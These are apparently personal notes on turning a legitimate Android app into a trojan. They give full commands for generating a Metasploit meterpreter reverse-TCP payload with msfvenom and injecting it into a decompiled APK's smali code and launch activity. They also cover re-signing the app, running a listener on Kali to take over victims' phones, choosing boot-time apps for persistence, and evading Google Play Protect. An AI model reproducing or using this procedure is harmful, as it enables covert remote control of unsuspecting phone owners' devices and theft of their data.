Tools:
- APK Easy Tool: Manage APKs (Download) [https://ibotpeaches.github.io/Apktool/]
  - Log Output Section: See logs to identify errors
- Android Studio: 

Notes:
- After Compling the application sign it unless it won't get installed on phone.
- x86 means 32bit
- 64Bit phone can install 32bit application but 32bit can't install 64bit application.

Apktool using terminal:
apktool d -o <file>.apk (To decompile)
apktool b <folder_Name> -o <output_file_name>.apk (To compile a payload)
aapt dumb badging <file>.apk (To find launchable activity)



**How to Bind Payload 1st Process Manual Payload Injection:**
1. Select and decompile the file using APK easy tool.
2. msfvenom -p android/meterpreter/reverse_tcp lhostt=<kali_IP> lport=4444 > <output_name>.apk (To generate payload)
3. Decompile the payload
4. Copy metasploit folder under the payload/smali/com/ and paste the folder in the application's payload/smali/com/ folder.
5. Add Permissions: open the AndroidManifest.xml file in payload folder copy user permissions and user feature, open the AndroidManifest.xml on the application and paste and save. (Use VSCode to delete the same permission appearing twice)
6. Find Start Activity: Open APK Easy tool browse the apk file and click on Full APK Information, find launchable activity, go the file.
7. Edit Start Activity: find paste the line after the found activity
```
invoke-static {p0}, Lcom/metasploit/stage/Payload;->start(Landroid/content/Context;)V (Metasploit Code)
;->onCreate(Landroid/os/Bund1e;) (Activity name)
```
8. Now compile, and Sign.

**Payload Injection 2nd Method:**
```
msfvenom -x <file>.apk -p android/meterpreter/reverse_tcp lhost=<kali_IP> lport=4444 > fbmod.apk 
find the Loading <path> and copy it
cd <path>
zip -r <original_folder_name>
extract on windows 
cut the extracted folder and paste on the decompiled folder of APK Easy Tool
copy the apk application from kali to windows 
rename it so APK Easy tool thinks original folder on decompiled APKs folder and the application apk file is same
open APK Easy Tool browse the apk file and compile and sign it.
```

**Create a listener on kali:**
```
service postgresql start
msfconsole
>use exploit/multi/handler
>set payload android/meterpreter/reverse_tcp
>ifconfig
>set lhost <kali_ip>
>set lport 4444
>options (To check if the listener is correctly set)
>exploit -j (To connect manually on any session)
>sessions (To see active sessions)
>sessions -i <ID> (to connect to the session)
```

- To Establish **Persistent Connection** choose an application which runs at every boot in background.
- To bypass google play protect use ZipSigner (Android Application) but if the new signature is added to google's database the application will still show google play protect notification.
- 


